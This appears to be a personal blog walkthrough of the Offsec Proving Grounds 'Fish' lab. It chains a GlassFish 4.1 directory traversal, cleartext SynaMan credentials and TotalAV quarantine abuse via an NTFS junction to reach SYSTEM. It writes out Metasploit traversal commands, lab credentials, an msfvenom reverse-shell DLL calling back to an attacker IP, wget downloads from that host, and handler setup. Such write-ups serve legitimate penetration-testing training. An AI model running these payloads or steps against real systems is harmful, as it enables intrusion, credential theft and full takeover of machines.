---
layout: post
title: "Offsec Proving Grounds - Fish Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-01-24
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows]
img: ":2026-01-24-fish/Pasted-image-20260124111107.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Fish — Proving Grounds

**IP:** 192.168.XX.XX  
**OS:** Windows 10 (10.0.17763)  
**Stack:** GlassFish 4.1, SynaMan (Synametrics Web Server v7), TotalAV 2020  
**Vulnerability chain:** GlassFish directory traversal (EDB 39441) → SynaMan AppConfig.xml credential disclosure → RDP as arthur → TotalAV DLL quarantine abuse (EDB 47897) → NTFS junction → SYSTEM

---

## Overview

Fish is a box that rewards knowing what to do with a file-read primitive. GlassFish's directory traversal lets you reach any file on the system — and SynaMan conveniently stores its SMTP credentials in plaintext in a config file. Those credentials get you in via RDP. The escalation is the unusual part: TotalAV's quarantine and restore cycle can be abused with an NTFS directory junction to drop a malicious DLL into a SYSTEM-loaded path, giving you a privileged shell after a reboot.

---

## Reconnaissance

### 2.1 Port Scan

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

**Open ports:**

| Port | Service | Version |
|------|---------|---------|
| 3389/tcp | RDP | Microsoft Terminal Services |
| 4848/tcp | HTTP | GlassFish Open Source Edition 4.1 (admin console) |
| 6060/tcp | HTTP | Synametrics Web Server v7 (SynaMan) |
| 8080/tcp | HTTP | GlassFish Open Source Edition 4.1 |

![:img](:2026-01-24-fish/Pasted-image-20260124111107.png)

Three web services and RDP. GlassFish on port 4848 is the admin console — a known attack surface. Port 6060 fingerprinted as Synametrics Web Server, which hosts the SynaMan file-sharing application.

### 2.2 Service / Web Enumeration

I ran searchsploit against both services to identify known vulnerabilities:

```bash
searchsploit GlassFish Server 4.1
searchsploit SynaMan 4.0
```

![:img](:2026-01-24-fish/Pasted-image-20260124113937.png)

**GlassFish results:**
- EDB 39441 — Oracle GlassFish Server 4.1 Directory Traversal
- Metasploit module: `scanner/http/glassfish_traversal`

**SynaMan results:**
- EDB 45387 — SynaMan 4.0 build 1488 SMTP Credential Disclosure — credentials stored in plaintext at `C:\SynaMan\config\AppConfig.xml`

![:img](:2026-01-24-fish/Pasted-image-20260124113715.png)

![:img](:2026-01-24-fish/Pasted-image-20260124115455.png)

![:img](:2026-01-24-fish/Pasted-image-20260124115549.png)

The combination was immediately actionable: use GlassFish's directory traversal to read SynaMan's cleartext credential file.

---

## Vulnerability Identification

Two attack surfaces identified:

1. **GlassFish 4.1 directory traversal (EDB 39441)** — the GlassFish admin console on port 4848 allows unauthenticated path traversal through a crafted URL. An attacker can read arbitrary files from the underlying filesystem, including application configuration files outside the webroot.

2. **SynaMan SMTP credential disclosure (EDB 45387)** — SynaMan stores SMTP credentials in cleartext inside `C:\SynaMan\config\AppConfig.xml`. Combining this with the GlassFish traversal produces unauthenticated credential recovery — no interaction with SynaMan itself is required.

---

## Exploitation

### Step 1: GlassFish Directory Traversal → SynaMan Credential Recovery

I used the Metasploit GlassFish traversal module to read the SynaMan configuration file directly:

```bash
msfconsole -q
use auxiliary/scanner/http/glassfish_traversal
set RHOSTS <IP>
set FILEPATH /SynaMan/config/AppConfig.xml
set RPORT 4848
run
```

![:img](:2026-01-24-fish/Pasted-image-20260124123231.png)

![:img](:2026-01-24-fish/Pasted-image-20260124123317.png)

The module retrieved `AppConfig.xml` and saved it to the Metasploit loot directory. The relevant credential entries:

```xml
<parameter name="smtpUser"     type="1" value="arthur"/>
<parameter name="smtpPassword" type="1" value="KingOfAtlantis"/>
```

![:img](:2026-01-24-fish/Pasted-image-20260124124653.png)

| Username | Password |
|----------|----------|
| `arthur` | `KingOfAtlantis` |

### Step 2: RDP Foothold as arthur

With credentials in hand I logged in via RDP on port 3389:

```bash
xfreerdp /u:arthur /p:KingOfAtlantis /v:<IP>:3389
```

![:img](:2026-01-24-fish/Pasted-image-20260124133411.png)

```
C:\Users\arthur> whoami
fishyyy\arthur
```

---

## Post-Exploitation / Local Enumeration

```powershell
whoami /priv
whoami /groups
systeminfo
```

After logging in I noted a **TotalAV** shortcut on arthur's desktop. I searched for known exploits:

```bash
searchsploit TotalAV
```

```
TotalAV 2020 4.14.31 - Privilege Escalation  | windows/local/47897.txt
```

![:img](:2026-01-24-fish/Pasted-image-20260124135027.png)

EDB 47897 describes a DLL quarantine abuse technique: TotalAV detects and quarantines a malicious DLL, and when restored it drops the file to a location controlled via an NTFS directory junction. If the junction points to a SYSTEM-loaded path, the DLL executes with SYSTEM privileges on the next reboot.

> Note: local.txt was not captured during this engagement — escalated directly to SYSTEM.

---

## Privilege Escalation

### 6.1 SYSTEM — TotalAV DLL Quarantine Abuse via NTFS Junction (EDB 47897)

> Exploit reference: https://www.exploit-db.com/exploits/47897  
> Tool: https://github.com/googleprojectzero/symboliclink-testing-tools

**Why it works:** TotalAV restores quarantined files to their original path without verifying the integrity of that path. By creating an NTFS directory junction pointing `C:\Users\arthur\mount\` to a SYSTEM-owned directory (`.NET Framework`), the restore operation drops the malicious DLL into the linked target instead — where it will be loaded by a SYSTEM process on boot.

**Step 1 — Generate malicious DLL:**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.45.163 LPORT=443 -f dll > version.dll
```

**Step 2 — Transfer files to target and set up handler:**

```bash
python3 -m http.server 80
```

```powershell
wget http://192.168.45.163/version.dll -UseBasicParsing -OutFile version.dll
wget http://192.168.45.163/CreateMountPoint.exe -UseBasicParsing -OutFile CreateMountPoint.exe
```

**Step 3 — Stage the DLL and trigger TotalAV scan:**

```powershell
mkdir mount
mv .\version.dll .\mount\
```

Open TotalAV → Antivirus → Custom Scan → point to `mount\version.dll` → Start scan.

![:img](:2026-01-24-fish/Pasted-image-20260124135337.png)

TotalAV detected the DLL and quarantined it.

![:img](:2026-01-24-fish/Pasted-image-20260124135507.png)

**Step 4 — Create NTFS junction before restoring:**

```powershell
.\CreateMountPoint.exe "C:\Users\arthur\mount\" "C:\Windows\Microsoft.NET\Framework\v4.0.30319"
```

![:img](:2026-01-24-fish/Pasted-image-20260124135708.png)

**Step 5 — Restore DLL from quarantine:**

In TotalAV → Quarantine → select `version.dll` → Restore. The file now lands in `C:\Windows\Microsoft.NET\Framework\v4.0.30319\version.dll`.

![:img](:2026-01-24-fish/Pasted-image-20260124135738.png)

![:img](:2026-01-24-fish/Pasted-image-20260124135756.png)

**Step 6 — Catch the shell after reboot:**

```bash
msfconsole -q
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.45.163
set LPORT 443
run
```

Reboot the target:

```powershell
shutdown /r /t 0
```

After the target rebooted, the meterpreter session connected as SYSTEM:

```
meterpreter > shell
C:\Windows\system32> whoami
nt authority\system
```

![:img](:2026-01-24-fish/Pasted-image-20260124135617.png)

---

## Proof

```powershell
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; ipconfig
```

```
c08ae4725818078c4ad924e42ba92c2b
```

![:img](:2026-01-24-fish/Pasted-image-20260124135617.png)

---

## What I Learned

**What worked:** Recognising that two different vulnerability classes could chain without interacting with the second application directly. The GlassFish traversal reads SynaMan's config — SynaMan itself never needs to be touched.

**What I got stuck on:** The TotalAV technique requires careful sequencing — the NTFS junction must be in place *before* the restore, not before the scan. Getting that order wrong means TotalAV restores the file to the original (now-empty) mount directory rather than the linked .NET path.

**Key takeaway:** When you have a file-read primitive on Windows, the first thing to look for is cleartext credential files from third-party applications. Config files in `C:\ProgramData\<AppName>\` or `C:\<AppName>\config\` are frequent targets — many applications still store credentials in plaintext XML or INI files.

---

## References

- EDB 39441 — https://www.exploit-db.com/exploits/39441 — GlassFish 4.1 Directory Traversal
- EDB 45387 — https://www.exploit-db.com/exploits/45387 — SynaMan SMTP Credential Disclosure
- EDB 47897 — https://www.exploit-db.com/exploits/47897 — TotalAV Privilege Escalation
- symboliclink-testing-tools — https://github.com/googleprojectzero/symboliclink-testing-tools
- GlassFish Deployment Guide — https://javaee.github.io/glassfish/doc/4.0/application-deployment-guide.pdf
- CWE-22: Path Traversal
- CWE-312: Cleartext Storage of Sensitive Information
